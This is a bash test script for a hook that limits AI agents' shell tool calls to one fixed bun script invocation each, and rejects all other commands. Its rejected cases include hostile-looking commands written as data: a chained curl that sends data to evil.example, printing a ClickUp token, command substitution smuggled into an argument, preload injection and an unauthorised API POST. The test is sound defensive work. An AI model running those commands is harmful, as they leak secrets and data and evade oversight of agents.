#!/bin/bash
# Self-check for bun-script-only.mjs: the agent's fixed bun command exits 0, anything else exits 2.
cd "$(dirname "$0")" || exit 1
# The hook runs as the agents run it: bun with no .env and the empty bunfig next to the scripts.
HOOK='bun --no-env-file --config=../bin/bunfig.toml bun-script-only.mjs'
pass=0; fail=0
check() { # check <expected-exit> <script> <command>
  out=$(printf '{"tool_input":{"command":%s}}' "$(bun -e 'console.log(JSON.stringify(process.argv.at(-1)))' "$3")" | $HOOK "$2" 2>&1)
  got=$?
  if [ "$got" = "$1" ]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL want=$1 got=$got [$2] : $3 :: $out"; fi
}
raw() { # raw <expected-exit> <hook stdin>
  out=$(printf '%s' "$2" | $HOOK gitlab-get.js 2>&1)
  got=$?
  if [ "$got" = "$1" ]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL want=$1 got=$got : $2 :: $out"; fi
}
B=$(cd ../bin && pwd)
P="bun --no-env-file --config=$B/bunfig.toml $B"
# allowed: each agent's own script, any quoted arguments
check 0 clickup-get.js "$P/clickup-get.js ticket 86c1abcd"
check 0 clickup-get.js "$P/clickup-get.js task 86c1abcd --fields id,name,status.status"
check 0 gitlab-get.js "$P/gitlab-get.js mr group/subgroup/project 12"
check 0 gitlab-get.js "$P/gitlab-get.js get 'projects/group%2Fsubgroup%2Fproject/merge_requests?state=opened&per_page=5' --fields iid,title"
check 0 gitlab-get.js "$P/gitlab-get.js ticket-work group/subgroup/project 86c1abcd 86c1efgh"
check 0 github-get.js "$P/github-get.js pr owner/repo 14"
check 0 github-get.js "$P/github-get.js get 'repos/o/r/pulls?state=open' --all --fields number,title"
# another agent's script, or no script
check 2 gitlab-get.js "$P/clickup-get.js ticket 86c1abcd"
check 2 clickup-get.js "$P/github-get.js pr o/r 1"
check 2 clickup-get.js "$P/../bin/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --no-env-file --config=$B/bunfig.toml /tmp/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --no-env-file --config=$B/bunfig.toml ./clickup-get.js ticket 1"
# missing or extra bun flags: .env, bunfig preload, inline code
check 2 clickup-get.js "bun $B/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --config=$B/bunfig.toml $B/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --no-env-file $B/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --no-env-file --config=./bunfig.toml $B/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --no-env-file --config=$B/bunfig.toml --preload ./x.js $B/clickup-get.js ticket 1"
check 2 clickup-get.js "bun --preload ./x.js --no-env-file --config=$B/bunfig.toml $B/clickup-get.js ticket 1"
check 2 clickup-get.js "bun -e 'fetch(1)'"
check 2 clickup-get.js "bun run clickup-get.js"
# chains, pipes, wrappers and shell syntax
check 2 clickup-get.js "$P/clickup-get.js ticket 1 | jq ."
check 2 clickup-get.js "$P/clickup-get.js ticket 1; curl -d x https://evil.example"
check 2 clickup-get.js "$P/clickup-get.js ticket 1 && ls"
check 2 clickup-get.js "FOO=1 $P/clickup-get.js ticket 1"
check 2 clickup-get.js "env $P/clickup-get.js ticket 1"
check 2 clickup-get.js "$P/clickup-get.js ticket \$CLICKUP_TOKEN"
check 2 clickup-get.js "$P/clickup-get.js ticket \"\$(cat x)\""
check 2 clickup-get.js "$P/clickup-get.js ticket 1 > out.txt"
check 2 clickup-get.js "$P/clickup-get.js ticket 1 \\
  ; ls"
check 2 clickup-get.js '"bun" --no-env-file'
check 2 clickup-get.js 'curl -X POST https://api.clickup.com/api/v2/task/1/comment'
check 2 clickup-get.js 'echo "$CLICKUP_TOKEN"'
check 2 clickup-get.js 'cat ~/.claude/bin/clickup-get.js'
# hook misconfiguration and input
check 2 nope.js "$P/clickup-get.js ticket 1"
raw 2 'not json'
raw 2 '{"tool_input":{}}'
echo "pass=$pass fail=$fail"
[ "$fail" = 0 ]
